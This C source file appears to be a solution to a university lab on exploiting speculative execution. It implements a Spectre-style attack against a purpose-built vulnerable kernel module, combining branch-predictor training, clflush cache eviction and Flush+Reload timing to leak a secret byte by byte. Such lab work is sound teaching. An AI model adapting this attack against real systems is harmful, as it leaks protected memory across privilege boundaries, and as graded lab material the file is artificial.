/*
 * Exploiting Speculative Execution
 *
 * Part 2
 */

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

#include "labspectre.h"
#include "labspectreipc.h"

#define NUMBER_OF_TRAINING_SAMPLES 100
#define L2_L3_THRESHOLD 120     // 118 (Threshold from Lab 2: 1.5.txt) + 2
#define SELECTED_SMALL_OFFSET 0

// Iterates through the frequency array to find which value has the highest count
int mode(int frequency[], int length) {
    int max_count = -1;
    int most_occurring_value = -1;

    for (int i = 0; i < length; i++) {
        if (frequency[i] > max_count) {
            max_count = frequency[i];
            most_occurring_value = i;
        }
    }

    return most_occurring_value;
}

/*
 * call_kernel_part2
 * Performs the COMMAND_PART2 call in the kernel
 *
 * Arguments:
 *  - kernel_fd: A file descriptor to the kernel module
 *  - shared_memory: Memory region to share with the kernel
 *  - offset: The offset into the secret to try and read
 */
static inline void call_kernel_part2(int kernel_fd, char *shared_memory, size_t offset) {
    spectre_lab_command local_cmd;
    local_cmd.kind = COMMAND_PART2;
    local_cmd.arg1 = (uint64_t)shared_memory;
    local_cmd.arg2 = offset;

    write(kernel_fd, (void *)&local_cmd, sizeof(local_cmd));
}

/*
 * run_attacker
 *
 * Arguments:
 *  - kernel_fd: A file descriptor referring to the lab vulnerable kernel module
 *  - shared_memory: A pointer to a region of memory shared with the kernel
 */
int run_attacker(int kernel_fd, char *shared_memory) {
    char leaked_str[SHD_SPECTRE_LAB_SECRET_MAX_LEN];
    size_t current_offset = 0;

    printf("Launching attacker\n");

    for (current_offset = 0; current_offset < SHD_SPECTRE_LAB_SECRET_MAX_LEN; current_offset++) {
        char leaked_byte;

        // [Part 2]- Fill this in!

        // Stores the frequency of each inferred value within a 100-sample window to reduce noise
        // by selecting the most frequent value
        int frequency[SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES];
        memset(frequency, 0, sizeof(frequency));

        for (int i = 0; i < NUMBER_OF_TRAINING_SAMPLES; i++) {
            // Trains the branch predictor to favor the if branch by calling the method with a small offset
            call_kernel_part2(kernel_fd, shared_memory, SELECTED_SMALL_OFFSET);

            // Evicts the entire 256-page memory region from cache using clflush
            for (int j = 0; j < SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES; j++) {
                uintptr_t base_address = (uintptr_t) shared_memory;
                uintptr_t target_address = (uintptr_t) (base_address + SHD_SPECTRE_LAB_PAGE_SIZE * j);
                clflush((void *) target_address);
            }

            // Invokes the victim function to leak a specific secret byte by setting the correct offset
            call_kernel_part2(kernel_fd, shared_memory, current_offset);

            // Reloads the memory region, timing each access and using the measured latency
            // to infer the value of the secret
            for (int j = 0; j < SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES; j++) {
                uintptr_t base_address = (uintptr_t) shared_memory;
                uintptr_t target_address = (uintptr_t) (base_address + SHD_SPECTRE_LAB_PAGE_SIZE * j);
                uint64_t measured_time = time_access((void *) target_address);

                // If the access is below the threshold (i.e., "fast"), it was likely cached from speculative execution
                if (measured_time < L2_L3_THRESHOLD) {
                    frequency[j]++;
                }
            }
        }

        leaked_byte = (char) mode(frequency, SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES);
        leaked_str[current_offset] = leaked_byte;
        if (leaked_byte == '\x00') {
            break;
        }
    }

    printf("\n\n[Part 2] We leaked:\n%s\n", leaked_str);

    close(kernel_fd);
    return EXIT_SUCCESS;
}
